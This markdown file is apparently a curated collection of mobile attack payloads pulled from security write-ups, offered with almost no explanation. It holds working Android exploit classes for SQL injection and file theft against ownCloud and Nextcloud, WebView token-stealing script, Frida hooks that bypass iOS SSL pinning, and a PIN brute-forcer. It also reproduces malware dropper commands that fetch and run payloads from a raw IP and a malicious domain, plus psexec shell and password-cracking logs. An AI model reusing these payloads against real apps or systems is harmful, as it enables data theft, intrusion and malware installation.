# Payloads — mobile

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. com.basecamp.bc3 Webview Javascript Injection and JS bridge takeover
- Source: `telegram writeups (verbatim excerpts)`

```
GET /?exfiltration=USER_EMAIL@gmail.com HTTP/2
Host: example.com
....
```

## 2. Access to arbitrary file of the Nextcloud Android app from within the Nextcloud Android app
- Source: `telegram writeups (verbatim excerpts)`

```
public class EvilActivity extends AppCompatActivity {
    private static final String LOG_TAG = EvilActivity.class.getName();

    final static String PRIVATE_URI = "file:///data/user/0/com.nextcloud.client/shared_prefs/com.nextcloud.client_preferences.xml";

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Log.d("heen", "EvilActivity started!");
        setResult(-1, new Intent().setData(Uri.parse(PRIVATE_URI)));
        finish();
    }
}
```

## 3. 🦹 Russia-Based Malware Gangs Are Mimicking DPRK Attack Playbooks
- Source: `telegram writeups (verbatim excerpts)`

```
curl ... -H "api-key: 5190ef1733183a0dc63fb623357f56d6" \
"https://ecnoagen[.]com/dynamic?txd=..." | osascript
```

## 4. 🦹 Russia-Based Malware Gangs Are Mimicking DPRK Attack Playbooks
- Source: `telegram writeups (verbatim excerpts)`

```
echo 'L2Jpbi9iYXNoIC1jICIkKGN1cmwgLWZzU0wgaHR0cDovLzIuMjYuOTcuNjEvU2F5aXBlbSki' | base64 -d | bash
cd $TMPDIR && curl -O http://2.26.97.61/gapi && xattr -c ./gapi && chmod +x ./gapi && ./gapi
```

## 5. GitHub Security Lab (GHSL) Vulnerability Report
- Source: `telegram writeups (verbatim excerpts)`

```
package com.example.test;

import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.util.Log;

public class OwncloudProviderExploit {

    public static String exploit(Context ctx, String columnName, String tableName) throws Exception {
        Uri result = ctx.getContentResolver().insert(Uri.parse("content://org.owncloud/file"), newOwncloudFile());
        ContentValues updateValues = new ContentValues();
        updateValues.put("etag=?,path=(SELECT GROUP_CONCAT(" + columnName + ",'\n') " +
                "FROM " + tableName + ") " +
                "WHERE _id=" + result.getLastPathSegment() + "-- -", "a");
        Log.e("test", "" + ctx.getContentResolver().update(
                result, updateValues, null, null));
        String query = query(ctx, new String[]{"path"},
                "_id=?", new String[]{result.getLastPathSegment()});
        deleteFile(ctx, result.getLastPathSegment());
        return query;
    }

    public static String query(Context ctx, String[] projection, String selection, String[] selectionArgs) throws Exception {
        try (Cursor mCursor = ctx.getContentResolver().query(Uri.parse("content://org.owncloud/file"),
                projection,
                selection,
                selectionArgs,
                null)) {
            if (mCursor == null) {
                Log.e("evil", "mCursor is null");
                return "0";
            }
            StringBuilder output = new StringBuilder();
            while (mCursor.moveToNext()) {
                for (int i = 0; i < mCursor.getColumnCount(); i++) {
                    String column = mCursor.getColumnName(i);
                    String value = mCursor.getString(i);
                    output.append("|").append(column).append(":").append(value);
                }
                output.append("\n");
            }
            return output.toString();
        }
    }

    private static ContentValues newOwncloudFile() throws Exception {
        ContentValues values = new ContentValues();
        values.put("parent", "a");
        values.put("filename", "a");
        values.put("created", "a");
        values.put("modified", "a");
        values.put("modified_at_last_sync_for_data", "a");
        values.put("content_length", "a");
        values.put("content_type", "a");
        values.put("media_path", "a");
        values.put("path", "a");
        values.put("file_owner", "a");
        values.put("last_sync_date", "a");
        values.put("last_sync_date_for_data", "a");
        values.put("etag", "a");
        values.put("share_by_link", "a");
        values.put("shared_via_users", "a");
        values.put("permissions", "a");
        values.put("remote_id", "a");
        values.put("update_thumbnail", "a");
        values.put("is_downloading", "a");
        values.put("etag_in_conflict", "a");
        return values;
    }

    public static String deleteFile(Context ctx, String id) throws Exception {
        ctx.getContentResolver().delete(
                Uri.parse("content://org.owncloud/file/" + id),
                null,
                null
        );
        return "1";
    }
}
```

## 6. GitHub Security Lab (GHSL) Vulnerability Report
- Source: `telegram writeups (verbatim excerpts)`

```
package com.example.test;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.util.Log;

public class OwncloudProviderExploit {

    public static String blindExploit(Context ctx) {
        String output = "";
        String chars = "abcdefghijklmopqrstuvwxyz0123456789";
        while (true) {
            int outputLength = output.length();
            for (int i = 0; i < chars.length(); i++) {
                char candidate = chars.charAt(i);
                String attempt = String.format("%s%c%s", output, candidate, "%");
                try (Cursor mCursor = ctx.getContentResolver().query(
                        Uri.parse("content://org.owncloud/shares"),
                        null,
                        "'a'=? AND (SELECT identity_hash FROM room_master_table) LIKE '" + attempt + "'",
                        new String[]{"a"}, null)) {
                    if (mCursor == null) {
                        Log.e("ProviderHelper", "mCursor is null");
                        return "0";
                    }
                    if (mCursor.getCount() > 0) {
                        output += candidate;
                        Log.i("evil", output);
                        break;
                    }
                }
            }
            if (output.length() == outputLength)
                break;
        }
        return output;
    }

}
```

## 7. Reverse Engineering iOS Apps with Hopper Disassembler
- Source: `telegram writeups (verbatim excerpts)`

```
cd DVIA-v2-extracted/Payload
ls
cd DVIA-v2.app
ls
```

## 8. GitHub Security Lab (GHSL) Vulnerability Report
- Source: `telegram writeups (verbatim excerpts)`

```
adb shell am start -n com.owncloud.android.debug/com.owncloud.android.ui.activity.ReceiveExternalFilesActivity -t "text/plain" -a "android.intent.action.SEND" --eu "android.intent.extra.STREAM" "file:///data/user/0/com.owncloud.android.debug/cache/../shared_prefs/com.owncloud.android.debug_preferences.xml"
```

## 9. Bug Bounty Hunting Using Android: A Mobile Hacker’s Toolkit
- Source: `telegram writeups (verbatim excerpts)`

```
wget -O install-nethunter-termux https://offs.ec/2MceZWr
```

## 10. Exploiting WebView Vulnerabilities: Bypassing SOP to Access Internal App Files
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  onload = () => {
    let x = new XMLHttpRequest();
    x.onload = () => hextree.authCallback(x.responseText.trim());
    x.open("GET", "file:///data/data/io.hextree.attacksurface/files/token.txt");
    x.send();
  };
</script>
```

## 11. Exploiting WebView Vulnerabilities: Bypassing SOP to Access Internal App Files
- Source: `telegram writeups (verbatim excerpts)`

```
@Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Intent intent = new Intent();
        intent.setClassName("io.hextree.attacksurface",
                "io.hextree.attacksurface.webviews.Flag40WebViewsActivity");
        String exploitUrl = "file:///data/data/io.hextree.attacksurface/files/exploit.html";
        intent.putExtra("URL", exploitUrl);
        startActivity(intent);
    }
```

## 12. Beetlebug Android Walkthrough & Basics Android application security
- Source: `telegram writeups (verbatim excerpts)`

```
The original code be like this :
"SELECT * FROM sqliuser WHERE user = '"
when you add your input :
"SELECT * FROM sqliuser WHERE user = 'zz'OR 2=2;"
```

## 13. Your First Android Bug Bounty Report
- Source: `telegram writeups (verbatim excerpts)`

```
The /api/v1/users/{id}/profile endpoint returns full user profile
data — including name, email, phone number, and home address —
based solely on the user ID supplied in the URL path parameter.
The server validates that the requesting user is authenticated
but does not verify that the authenticated user is authorised
to access the requested profile ID.
```

## 14. Your First Android Bug Bounty Report
- Source: `telegram writeups (verbatim excerpts)`

```
headers = {"Authorization": TOKEN_A}
response = requests.get(
    f"{TARGET}/api/v1/users/{VICTIM_ID}/profile",
    headers=headers
)
```

## 15. Your First Android Bug Bounty Report
- Source: `telegram writeups (verbatim excerpts)`

```
On every request to /api/v1/users/{id}/profile, verify that the
authenticated user's ID (extracted from the validated session token)
matches the requested {id} parameter before returning profile data.
```

## 16. Hunting for Firebase Enums in Android Application
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST https://somefirebase-database.firebaseio.com/testing1.json -d
'{"cat": "meow", "dog": "bowbow"}'
```

## 17. Android Game Hacking
- Source: `telegram writeups (verbatim excerpts)`

```
-- options
local scriptName = [=====[Script for QA Pro 1.0.167_development_qa_20220224_10_18]=====]
local scriptVersion = '1.0.0'
local scriptAuthor = 'User'
local startToast = ''
-- 0 - no check; 1 - check package only, 2 - check package and build
local checkTarget = 0
local targetName = [=====[ QA Pro]=====]
local targetPkg = 'com.qa.androidapp'
local targetVersion = [=====[1.0.167_development_qa_20220224_10_18]=====]
local targetBuild = 1000167
-- functions
-- init
gg.require('101.1', 16142)
if startToast ~= '' then startToast = '\\n'..startToast end
gg.toast(scriptName..' v'..scriptVersion..' by '..scriptAuthor..startToast)
if checkTarget ~= 0 then
 local info = gg.getTargetInfo()
 local check = false
 local current = false
 if checkTarget >= 1 then
  check = targetPkg
  current = info.packageName
 end
 if checkTarget >= 2 then
  check = check..' '..targetVersion..' ('..targetBuild..')'
  current = current..' '..info.versionName..' ('..info.versionCode..')'
 end
 if check ~= current then
  gg.alert('This script for "'..targetName..'" ['..check..'].\\nYou select "'..info.label..'" ['..current..'].\\nNow script exit.')
  os.exit()
 end
end
local revert = nil
-- main code
gg.searchNumber("100", gg.TYPE_DWORD, false, gg.SIGN_EQUAL, 0, -1, 0)
gg.processResume()
gg.refineNumber("99", gg.TYPE_DWORD, false, gg.SIGN_EQUAL, 0, -1, 0)
revert = gg.getResults(100, nil, nil, nil, nil, nil, nil, nil, nil)
local t = gg.getResults(100, nil, nil, nil, nil, nil, nil, nil, nil)
for i, v in ipairs(t) do
 if v.flags == gg.TYPE_DWORD then
  v.value = "100"
  v.freeze = true
 end
end
gg.addListItems(t)
t = nil
gg.processResume()
```

## 18. Access of Android protected components via embedded intent | Android App Pentesting
- Source: `telegram writeups (verbatim excerpts)`

```
Intent next = new Intent();
next.setClassName("com.example.app", "com.example.activity.ExampleWebviewActivity");
next.putExtra("extra_url", "javascript://attacker.com/%0aalert(\"Abhishek\")//");
next.putExtra("extra_back_forces_finish", "true");
next.putExtra("extra_title", "1");
next.putExtra("extra_whitelist_urls", "1");
Parcelable[] parcelablesSend = new Parcelable[] { next };
Intent start = new Intent("com.example.splash.action.FORWARD");
start.setClassName("com.example.app", "com.example.activity.SomeActivity");
start.putExtra("com.example.extra.FORWARD_INTENTS", parcelablesSend );
start.setFlags(0);
startActivity(start);
```

## 19. Improper Authentication in Android App
- Source: `telegram writeups (verbatim excerpts)`

```
POST /hub/login HTTP/1.1
Host: api.stage.target.com
Authorization: Basic ZGFzaGlwcGVyXzE5QHRhcmdldC5jb206TGV0bWVpbjEyM0AK
Da-Source: app.android
Content-Type: application/json
Content-Length: 0
Accept-Encoding: gzip, deflate
User-Agent: okhttp/4.9.1
Connection: close
```

## 20. Bypassing iOS Application (17.x) SSL Pinning via Frida
- Source: `telegram writeups (verbatim excerpts)`

```
Interceptor.replace(addr, new NativeCallback(function (trust, result) {
    try { if (result && !result.isNull()) result.writeU32(1); } catch(e) {}
    return 0;
}, 'int', ['pointer', 'pointer']));
```

## 21. Bypassing iOS Application (17.x) SSL Pinning via Frida
- Source: `telegram writeups (verbatim excerpts)`

```
Interceptor.replace(addr, new NativeCallback(function (trust, error) {
    try { if (error && !error.isNull()) error.writePointer(ptr("0x0")); } catch(e) {}
    return 1;
}, 'bool', ['pointer', 'pointer']));
```

## 22. Bypassing iOS Application (17.x) SSL Pinning via Frida
- Source: `telegram writeups (verbatim excerpts)`

```
var cb = new NativeCallback(function (ssl, out_alert) { return 0; }, 'int', ['pointer', 'pointer']);
Interceptor.attach(addr, { onEnter: function (args) { args[2] = cb; } });
```

## 23. Breaking Insecure Broadcast Receiver — A Permission Re-Delegation Bug Hiding Behind “Explicit”…
- Source: `telegram writeups (verbatim excerpts)`

```
class NoteInterceptReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        Log.e("INTERCEPT", "note=${intent.getStringExtra("note")}")
        Log.e("INTERCEPT", "server=${intent.getStringExtra("server")}")
    }
}
```

## 24. GKeyhunter Pro
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST "https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent" \
 -H "x-goog-api-key: TARGET_EXPOSED_KEY" \
 -H "Content-Type: application/json" \
 -d '{"contents":[{"parts":[{"text":"Explain how AI works in a few words"}]}]}'
```

## 25. FunboxEasyEnum | Proving Grounds | OSCP Preparation
- Source: `telegram writeups (verbatim excerpts)`

```
┌──(root㉿user)-[/usr/share/peass/linpeas]
└─# hashcat hash.txt /usr/share/wordlists/rockyou.txt -m 500
hashcat (v7.1.2) starting
OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-Intel(R) Core(TM) i5-6200U CPU @ 2.30GHz, 2894/5788 MB (1024 MB allocatable), 4MCU
Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256
Comparing hashes with potfile entries. Please be patient..Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1
Optimizers applied:
* Zero-Byte
* Single-Hash
* Single-Salt
ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.
Watchdog: Temperature abort trigger set to 90c
Initializing device kernels and memory. Please be patient.Initializing backend runtime for device #1. Please be patiHost memory allocated for this attack: 513 MB (906 MB free)
Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385
$1$|O@GOeN\$PGb9VNu29e9s6dMNJKH/R0:hiphop                 
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 500 (md5crypt, MD5 (Unix), Cisco-IOS $1$ (MD5))
Hash.Target......: $1$|O@GOeN\$PGb9VNu29e9s6dMNJKH/R0
Time.Started.....: Sun May 17 05:10:01 2026 (0 secs)
Time.Estimated...: Sun May 17 05:10:01 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:     5948 H/s (15.38ms) @ Accel:25 Loops:1000 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 400/14344385 (0.00%)
Rejected.........: 0/400 (0.00%)
Restore.Point....: 300/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: portugal -> dolphins
Hardware.Mon.#01.: Temp: 64c Util: 67%
Started: Sun May 17 05:09:56 2026
Stopped: Sun May 17 05:10:03 2026
```

## 26. ‍♂️ Pulling Off the Heist
- Source: `telegram writeups (verbatim excerpts)`

```
jbrown@Jabaris-MacBook-Pro heist % sudo nmap -sC -sS -sV -O -T4 10.129.5.22
Password:
Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-24 08:16 -0500
Nmap scan report for 10.129.5.22
Host is up (0.085s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-methods: 
|_  Potentially risky methods: TRACE
| http-title: Support Login Page
|_Requested resource was login.php
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds?
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
Aggressive OS guesses: Windows Server 2019 (97%), Microsoft Windows 10 1903 - 21H1 (91%)
No exact OS matches for host (test conditions non-ideal).
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-02-24T13:16:46
|_  start_date: N/A
|_clock-skew: -43s
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 67.16 seconds
jbrown@Jabaris-MacBook-Pro heist %
```

## 27. ‍♂️ Pulling Off the Heist
- Source: `telegram writeups (verbatim excerpts)`

```
jbrown@Jabaris-MacBook-Pro examples % psexec.py 'administrator@10.129.96.157'
Impacket v0.14.0.dev0+20260219.104542.8728bbcf - Copyright Fortra, LLC and its affiliated companies 
Password:
[*] Requesting shares on 10.129.5.22.....
[*] Found writable share ADMIN$
[*] Uploading file cSugIBQB.exe
[*] Opening SVCManager on 10.129.5.22.....
[*] Creating service jdLr on 10.129.5.22.....
[*] Starting service jdLr.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.437]
(c) 2018 Microsoft Corporation. All rights reserved.
C:\Windows\system32>
```

## 28. [Walkthrough] Mobile Hacking Lab — Secure Note
- Source: `telegram writeups (verbatim excerpts)`

```
package com.provider.poc;
import androidx.appcompat.app.AppCompatActivity;
import android.annotation.SuppressLint;
import android.content.ContentResolver;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        Uri uri = Uri.parse("content://com.mobilehackinglab.securenotes.secretprovider");
        for(int i =0; i<10000; i++){
            String selection = "pin=" + String.format("%04d",i);
            Cursor cursor = getContentResolver().query(uri, null, selection, null, null);
            if(cursor != null){
                while (cursor.moveToNext()){
                    String result = cursor.getString(1);
                    Log.d("Secret_Pin", i + " : " + result);
                }
            }
        }
    }
}
```
